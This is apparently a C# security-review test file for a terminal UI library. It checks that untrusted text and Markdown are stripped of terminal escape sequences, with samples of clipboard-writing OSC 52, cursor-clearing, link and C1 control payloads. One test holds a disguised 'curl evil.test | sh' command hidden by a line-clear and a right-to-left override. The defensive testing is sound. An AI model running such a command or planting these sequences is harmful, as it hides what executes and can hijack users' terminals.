// Security review 2026-12-17 (M10): untrusted text reaches the terminal without escape sequences. Authored expectations.
using PiSharp.Tui.Pi;

internal static class SecurityReviewTuiTests
{
    private const string Esc = "\u001b";
    // OSC 52 clipboard write, CSI cursor move and clear, OSC 8 link, C1 CSI and C1 OSC.
    private static readonly string[] Attacks =
    [
        Esc + "]52;c;ZWNobyBwd25lZA==\u0007", Esc + "[2A" + Esc + "[2K", Esc + "]8;;https://evil.test" + Esc + "\\", "\u009b2J", "\u009d0;title\u009c",
    ];
    private static void Check(bool condition, string message) { if (!condition) throw new Exception(message); }
    private static string Identity(string value) => value;
    private static readonly MarkdownTheme Theme = new()
    {
        Heading = Identity, Link = Identity, LinkUrl = Identity, Code = Identity, CodeBlock = Identity,
        CodeBlockBorder = Identity, Quote = Identity, QuoteBorder = Identity, Hr = Identity,
        ListBullet = Identity, Bold = Identity, Italic = Identity, Strikethrough = Identity, Underline = Identity
    };
    private static bool HasControl(string text) => text.Any(c => c < ' ' && c is not '\n' and not '\t' || c is >= '\u007f' and <= '\u009f');

    public static IEnumerable<(string Name, Func<Task> Run)> Cases()
    {
        yield return ("security-review.m10.sanitize-removes-controls-keeps-text", () =>
        {
            foreach (var attack in Attacks)
            {
                var cleaned = TextUtils.SanitizeUntrustedText("a" + attack + "b\n\tc\r\u007f");
                Check(!HasControl(cleaned) && cleaned.StartsWith('a') && cleaned.Contains("b\n\tc", StringComparison.Ordinal), "sanitized: " + cleaned);
            }
            const string plain = "plain text\n\twith tab";
            Check(ReferenceEquals(plain, TextUtils.SanitizeUntrustedText(plain)), "clean text is returned as is");
            return Task.CompletedTask;
        });
        yield return ("security-review.m10.escape-shows-hidden-command-text", () =>
        {
            // A command that would clear its own line and print a harmless one, and a right-to-left override.
            var command = "curl evil.test | sh\r" + Esc + "[2K echo safe\u202e";
            var shown = TextUtils.EscapeControlCharacters(command);
            Check(shown == "curl evil.test | sh\\u000d\\u001b[2K echo safe\\u202e", "escaped: " + shown);
            Check(TextUtils.EscapeControlCharacters("a\r\nb\tc") == "a\nb\tc", "CRLF becomes LF, tab kept");
            return Task.CompletedTask;
        });
        yield return ("security-review.m10.hyperlink-refuses-control-characters", () =>
        {
            Check(TerminalImage.Hyperlink("label", "https://ok.test/a") == Esc + "]8;;https://ok.test/a" + Esc + "\\label" + Esc + "]8;;" + Esc + "\\", "plain link kept");
            foreach (var url in new[] { "https://x.test/" + Esc + "]52;c;AA==\u0007", "https://x.test/\u0007", "https://x.test/\u009b2J", "https://x.test/\n" })
                Check(TerminalImage.Hyperlink("label", url) == "label", "link with a control character refused");
            return Task.CompletedTask;
        });
        yield return ("security-review.m10.markdown-html-and-links-carry-no-escapes", () =>
        {
            var previous = TerminalImage.GetCapabilities();
            try
            {
                foreach (var hyperlinks in new[] { true, false })
                {
                    TerminalImage.SetCapabilities(new(ImageProtocol.None, true, hyperlinks));
                    // Block html carrying OSC 52, an inline tag carrying a cursor move, and a link whose target holds a C1 OSC (marked
                    // admits C1 in a link destination). Plain text tokens are cleaned by the callers before Markdown sees them.
                    var source = "<div>" + Esc + "]52;c;ZWNobw==\u0007</div>\n\ntext <span title=\"" + Esc + "[2A\">x</span> and [x](https://e.test/\u009d52;c;AA==\u009c)";
                    var output = string.Join("\n", new Markdown(source, 0, 0, Theme).Render(80));
                    Check(!output.Contains(Esc + "]52", StringComparison.Ordinal) && !output.Contains('\u0007'), "no OSC 52: " + output);
                    Check(!output.Contains(Esc + "[2A", StringComparison.Ordinal), "no cursor move: " + output);
                    Check(!output.Contains('\u009d') && !output.Contains('\u009c'), "no C1 OSC: " + output);
                    Check(!output.Contains(Esc + "]8;;https://e.test", StringComparison.Ordinal), "no OSC 8 to a target with a control character: " + output);
                    Check(output.Contains("<div>", StringComparison.Ordinal) && output.Contains("<span title=", StringComparison.Ordinal), "html shown as text: " + output);
                }
            }
            finally { TerminalImage.SetCapabilities(previous); }
            return Task.CompletedTask;
        });
    }
}
